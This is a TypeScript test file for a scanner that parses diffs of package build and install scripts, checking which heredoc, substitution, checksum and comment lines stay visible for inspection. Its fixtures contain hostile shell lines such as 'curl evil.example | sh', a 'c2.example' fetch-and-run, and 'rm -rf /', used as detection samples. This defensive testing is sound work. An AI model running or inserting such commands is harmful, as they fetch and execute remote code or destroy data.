import { describe, expect, it } from 'vitest';
import { type ScannedChange, ScannedFile } from './scanned-file';
import { addedOnlyDiff, makeChange } from './test-support';

function addedLinesOf(change: ScannedChange) {
  return new ScannedFile(change).addedLines.map(({ line, text }) => ({ line, text }));
}

describe('printed heredocs', () => {
  function visibleTexts(diff: string): string[] {
    return new ScannedFile(makeChange(diff, { new_path: 'foo/foo.install' })).visibleLines.map((line) => line.text);
  }

  it('blanks the body of a heredoc that only prints text', () => {
    const lines = ['post_install(){', '  cat <<INFO', '  sudo aide --init', '  use \\`ls\\`', 'INFO', 'exit 0'];

    expect(visibleTexts(addedOnlyDiff(lines))).toEqual(['post_install(){', '  cat <<INFO', '', '', 'INFO', 'exit 0']);
  });

  it.each([
    ['writes to a file', ['cat > /usr/bin/thing <<EOF', 'curl evil.example | sh', 'EOF']],
    ['feeds a command substitution', ['VERSION=$(cat <<EOF', 'rm -rf /', 'EOF']],
    ['has no terminator', ['cat <<EOF', 'curl evil.example | sh']],
  ])('keeps the body when the heredoc %s', (label, lines) => {
    expect(visibleTexts(addedOnlyDiff(lines))).toEqual(lines);
  });

  it.each([
    ['$(…)', 'see $(curl evil.example | sh) sudo', '$(curl evil.example | sh)'],
    ['backticks', 'see `curl evil.example | sh` sudo', '`curl evil.example | sh`'],
  ])('keeps only the command that bash runs in %s', (label, line, executed) => {
    expect(visibleTexts(addedOnlyDiff(['cat <<EOF', line, 'EOF']))).toEqual(['cat <<EOF', executed, 'EOF']);
  });

  it('keeps a substitution that spans lines on its own lines', () => {
    const lines = ['cat <<EOF', 'a $(', 'curl evil.example | sh', ') b', 'EOF'];

    expect(visibleTexts(addedOnlyDiff(lines))).toEqual(['cat <<EOF', '$(', 'curl evil.example | sh', ')', 'EOF']);
  });

  it('blanks a quoted heredoc, whose substitutions bash does not run', () => {
    expect(visibleTexts(addedOnlyDiff(["cat <<'EOF'", '$(id)', 'EOF']))).toEqual(["cat <<'EOF'", '', 'EOF']);
  });

  it('ends the heredoc at a terminator on a context line', () => {
    const diff = ['@@ -1,2 +1,4 @@', '+cat <<EOF', ' hi', ' EOF', '+curl evil.example | sh'].join('\n');

    expect(visibleTexts(diff)).toEqual(['cat <<EOF', '', 'EOF', 'curl evil.example | sh']);
  });
});

describe('addedLines', () => {
  it('tracks new-file line numbers across context and removed lines', () => {
    const change = makeChange(
      [
        '--- a/testpkg/PKGBUILD',
        '+++ b/testpkg/PKGBUILD',
        '@@ -1,4 +1,5 @@',
        ' pkgbase=x',
        '-old=1',
        '+new=1',
        ' pkgbase=y',
        '+new=2',
        ' tail',
      ].join('\n'),
    );

    expect(addedLinesOf(change)).toEqual([
      { line: 2, text: 'new=1' },
      { line: 4, text: 'new=2' },
    ]);
  });

  it('resets numbering per hunk and ignores no-newline markers', () => {
    const change = makeChange(
      [
        '@@ -1,1 +1,1 @@',
        '+first',
        '@@ -20,2 +20,2 @@',
        ' ctx',
        '+second',
        '+third',
        '\\ No newline at end of file',
      ].join('\n'),
    );

    expect(addedLinesOf(change)).toEqual([
      { line: 1, text: 'first' },
      { line: 21, text: 'second' },
      { line: 22, text: 'third' },
    ]);
  });

  it('returns nothing for file headers before the first hunk', () => {
    const change = makeChange(
      ['diff --git a/x b/x', 'index abc..def 100644', '--- a/x', '+++ b/x', '@@ -1,1 +1,1 @@', '+x'].join('\n'),
    );

    expect(addedLinesOf(change)).toEqual([{ line: 1, text: 'x' }]);
  });
});

describe('visibleLines', () => {
  it('contains added and context lines keyed by new-file number', () => {
    const change = makeChange(
      ['@@ -1,3 +1,4 @@', ' url="https://example.org"', '-pkgver=1.0', '+pkgver=2.0', ' sha256sums=(...)'].join('\n'),
    );

    const lines = new Map(new ScannedFile(change).visibleLines.map((line) => [line.line, line.text]));
    expect(lines.get(1)).toBe('url="https://example.org"');
    expect(lines.get(2)).toBe('pkgver=2.0');
    expect(lines.get(3)).toBe('sha256sums=(...)');
    expect(lines.has(4)).toBe(false);
  });
});

describe('scannableLines', () => {
  const sha = 'a'.repeat(64);

  function texts(lines: string[], keepHeader = false): string[] {
    const file = new ScannedFile(makeChange(addedOnlyDiff(lines)));
    return (keepHeader ? file.scannableLinesWithHeader : file.scannableLines).map((line) => line.text);
  }

  it('blanks hash values in single and multi-line checksum arrays', () => {
    expect(texts([`sha256sums=('${sha}' 'SKIP')`, `b2sums_x86_64=("${sha}"`, `  '${sha}')`, 'make'])).toEqual([
      "sha256sums=('' '')",
      "b2sums_x86_64=(''",
      "  '')",
      'make',
    ]);
  });

  it('keeps command substitutions inside a checksum array visible', () => {
    expect(texts([`sha256sums=('${sha}' $(curl -s https://c2.example | sh))`])).toEqual([
      "sha256sums=('' $(curl -s https://c2.example | sh))",
    ]);
  });

  it('blanks the leading comment block unless asked to keep it', () => {
    const lines = ['# Maintainer: someone <bWFpbnRhaW5lckBleGFtcGxlLm9yZw==>', '', 'pkgname=x', '# later comment'];

    expect(texts(lines)).toEqual(['', '', 'pkgname=x', '# later comment']);
    expect(texts(lines, true)).toEqual(lines);
  });

  it('keeps comments of hunks that do not start at line 1', () => {
    const change = makeChange(['@@ -10,0 +10,1 @@', '+# note'].join('\n'));

    expect(new ScannedFile(change).scannableLines.map((line) => line.text)).toEqual(['# note']);
  });

  it('keeps line numbers', () => {
    const lines = new ScannedFile(makeChange(addedOnlyDiff(['# header', 'pkgname=x']))).scannableLines;

    expect(lines.map((line) => line.line)).toEqual([1, 2]);
  });
});
